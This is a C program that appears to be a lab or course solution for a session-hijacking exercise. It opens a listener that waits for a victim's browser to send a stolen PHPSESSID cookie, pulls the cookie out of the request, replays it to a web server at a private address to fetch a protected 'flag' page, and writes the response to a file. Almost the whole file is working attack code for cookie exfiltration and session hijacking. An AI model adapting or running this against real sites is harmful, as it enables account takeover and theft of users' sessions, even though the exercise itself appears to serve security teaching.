#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <errno.h>

#define EXFIL_PORT 8081 //port the victim's browser calls back on
#define WEB_IP "192.168.1.203"//the victim web server
#define WEB_PORT 80
#define OUT_FILE "spoofed-stored.txt"
#define REQ_BUF_SIZE  4096
#define RESP_BUF_SIZE 65536


#define HIJACK_PAGE "/GradersPortalTask2.php" //Protected page holding the flag

// Sends all bytes through the socket, handling partial sends and interruptions
static int send_all(int sockfd, const char *buffer, size_t length)
{
    size_t total_sent = 0;
    while (total_sent < length) {
        ssize_t sent = send(sockfd, buffer + total_sent, length - total_sent, MSG_NOSIGNAL);
        if (sent < 0) {
            if (errno == EINTR) {
                continue;
            }
            return -1;
        }
        if (sent == 0) {
            return -1;
        }
        total_sent += (size_t)sent;
    }
    return 0;
}

int main(void)
{
    //1. Listening socket for the cookie
    int listen_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (listen_fd < 0) {
        exit(1);
    }

    //Required socket optimizations
    int opt = 1;
    if (setsockopt(listen_fd, SOL_SOCKET, SO_REUSEADDR, &opt, (socklen_t)sizeof(opt)) < 0) {
        printf("setsockopt(SO_REUSEADDR) failed...\n");
        close(listen_fd);
        exit(1);
    }
    if (setsockopt(listen_fd, SOL_SOCKET, SO_REUSEPORT, &opt, (socklen_t)sizeof(opt)) < 0) {
        printf("setsockopt(SO_REUSEPORT) failed...\n");
        close(listen_fd);
        exit(1);
    }

    struct sockaddr_in server_addr;
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_addr.s_addr = htonl(INADDR_ANY); //reachable as 192.168.1.201
    server_addr.sin_port = htons(EXFIL_PORT);

    if (bind(listen_fd, (struct sockaddr *)&server_addr, (socklen_t)sizeof(server_addr)) < 0) {
        close(listen_fd);
        exit(1);
    }
    if (listen(listen_fd, 1) < 0) {
        close(listen_fd);
        exit(1);
    }

    //2. Wait for the victim's browser to connect
    int conn_fd = accept(listen_fd, NULL, NULL);
    if (conn_fd < 0) {
        close(listen_fd);
        exit(1);
    }

    //Read the exfiltration request until the end of its headers ("\r\n\r\n")
    char request[REQ_BUF_SIZE] = {0};
    size_t received = 0;
    while (strstr(request, "\r\n\r\n") == NULL && received < sizeof(request) - 1) {
        ssize_t n = recv(conn_fd, request + received, sizeof(request) - 1 - received, 0);
        if (n <= 0) {
            break;
        }
        received += (size_t)n;
    }

    /* Request line:  GET /?c=PHPSESSID=... HTTP/1.1
       -> take everything after "?c=" up to the first space = the stolen cookie */
    char cookie[REQ_BUF_SIZE] = {0};
    const char *marker = strstr(request, "?c=");
    if (marker != NULL) {
        const char *p = marker + 3; //strlen("?c=") == 3
        size_t i = 0;
        while (*p != '\0' && *p != ' ' && *p != '\r' && *p != '\n' && i < sizeof(cookie) - 1) {
            cookie[i++] = *p++;
        }
        cookie[i] = '\0';
    }
    if(cookie[0] == '\0'){
        close(conn_fd);
        close(listen_fd);
        return 1;
    }

    //3. Acknowledge the browser, close the exfil channel
    const char *ack = "HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
    if (send_all(conn_fd, ack, strlen(ack)) < 0){
      close(conn_fd);
      close(listen_fd);
      return 1;
    }
    close(conn_fd);
    close(listen_fd);

    //4. Session hijacking: fetch the protected page
    char http_request[2048];
    int req_len = snprintf(http_request, sizeof(http_request),
                           "GET " HIJACK_PAGE " HTTP/1.1\r\n"
                           "Host: 192.168.1.203:80\r\n"
                           "Cookie: %s\r\n"
                           "Connection: close\r\n"
                           "\r\n",
                           cookie);
    if (req_len < 0 || (size_t)req_len >= sizeof(http_request)) {
        exit(1);
    }

    int web_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (web_fd < 0) {
        exit(1);
    }
    opt = 1;
    if (setsockopt(web_fd, SOL_SOCKET, SO_REUSEADDR, &opt, (socklen_t)sizeof(opt)) < 0) {
        printf("setsockopt(SO_REUSEADDR) failed...\n");
        close(web_fd);
        exit(1);
    }
    if (setsockopt(web_fd, SOL_SOCKET, SO_REUSEPORT, &opt, (socklen_t)sizeof(opt)) < 0) {
        printf("setsockopt(SO_REUSEPORT) failed...\n");
        close(web_fd);
        exit(1);
    }

    struct sockaddr_in web_addr;
    memset(&web_addr, 0, sizeof(web_addr));
    web_addr.sin_family = AF_INET;
    web_addr.sin_addr.s_addr = inet_addr(WEB_IP);
    web_addr.sin_port = htons(WEB_PORT);

    if (connect(web_fd, (struct sockaddr *)&web_addr, (socklen_t)sizeof(web_addr)) < 0) {
        close(web_fd);
        exit(1);
    }

    //Send the hijacked request; the stolen page comes back on the same socket
    if (send_all(web_fd, http_request, (size_t)req_len) < 0){
      close(web_fd);
      return 1;
    }

    //5. Save the raw response to spoofed-stored.txt
    FILE *out = fopen(OUT_FILE, "wb");
    if (out == NULL) {
        close(web_fd);
        exit(1);
    }

    char response[RESP_BUF_SIZE];
    ssize_t n;
    while ((n = recv(web_fd, response, sizeof(response), 0)) > 0) {
        if (fwrite(response, 1, (size_t)n, out) != (size_t)n){
            fclose(out);
            close(web_fd);
            return 1;
        }
    }
    if (n < 0) {
      close(web_fd);
      return 1;
    }

    fclose(out);
    close(web_fd);
    return 0;
}
